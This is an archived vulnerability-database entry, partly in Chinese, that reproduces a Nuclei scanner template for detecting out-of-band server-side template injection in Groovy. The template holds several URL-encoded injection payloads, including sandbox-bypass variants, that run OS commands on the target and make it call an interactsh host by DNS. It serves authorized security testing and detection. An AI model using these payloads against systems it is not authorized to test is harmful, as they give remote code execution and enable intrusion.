---
title: 'groovy-oob: Groovy - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Groovy
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/groovy-oob.yaml
biupoc_url: https://poc.biu.life/ti/uMgUN4c9oF7L1UkEN_7E6qTd9RGkQVgILbN_AY0hJAFIb0AidIbChPIw4qySUJJ7nW2yi-Mxgdcv5MEoOSWwYfyNN6M0Lvw
references:
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://portswigger.net/research/server-side-template-injection
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://hnsecurity.it/blog/groovy-template-engine-exploitation-notes-from-a-real-case-scenario/
---

# groovy-oob: Groovy - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uMgUN4c9oF7L1UkEN_7E6qTd9RGkQVgILbN_AY0hJAFIb0AidIbChPIw4qySUJJ7nW2yi-Mxgdcv5MEoOSWwYfyNN6M0Lvw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Groovy
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Groovy is a dynamic language with optional static type checking. It is similar to languages like Python, Ruby, Perl, and Smalltalk. It can be used as a scripting language for the Java platform.

## PoC

```yaml
id: groovy-oob

info:
  name: Groovy - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK,ritikchaddha
  severity: high
  description: |
    Apache Groovy is a dynamic language with optional static type checking. It is similar to languages like Python, Ruby, Perl, and Smalltalk. It can be used as a scripting language for the Java platform.
  reference:
    - https://docs.groovy-lang.org/
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md#groovy---command-execution
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,groovy,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - '%24%7Brce%3D%22nslookup%20-type%3DSRV%20{{interactsh-url}}%22%3Brce.execute%28%29.text%7D'
        - "%24%7B%22nslookup%20-type%3DSRV%20{{interactsh-url}}%22.exec()%7D"
        - "%24%7Bnew%20org.codehaus.groovy.runtime.MethodClosure(%22nslookup%20-type%3DSRV%20{{interactsh-url}}%22%2C%22execute%22).call()%7D"
        # Sandbox bypass
        - "%24%7B%20%40ASTTest(value%3D%7Bassert%20java.lang.Runtime.getRuntime().exec(%22nslookup%20-type%3DSRV%20{{interactsh-url}}%22)%7D)%20def%20x%20%7D"
        - "%24%7B%20new%20groovy.lang.GroovyClassLoader().parseClass(%22%40groovy.transform.ASTTest(value%3D%7Bassert%20java.lang.Runtime.getRuntime().exec(%5C%22nslookup%20-type%3DSRV%20{{interactsh-url}}%5C%22)%7D)def%20x%22)%20%7D"

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4a0a00473045022010b5e98da5cf7fe997be5d2ff2c4ad39b4037db9e3bcb6f50ee46cf83a2b66ea022100f8ecec2f82d7be36f4d593c9fef154ba66463d6024353dc1e2ec6f4b25741e92:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_groovy-oob-groovy-out-of-band-template-injection.yaml`](../../pocs/2025/2025_groovy-oob-groovy-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/groovy-oob.yaml
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://portswigger.net/research/server-side-template-injection
- https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
- https://hnsecurity.it/blog/groovy-template-engine-exploitation-notes-from-a-real-case-scenario/
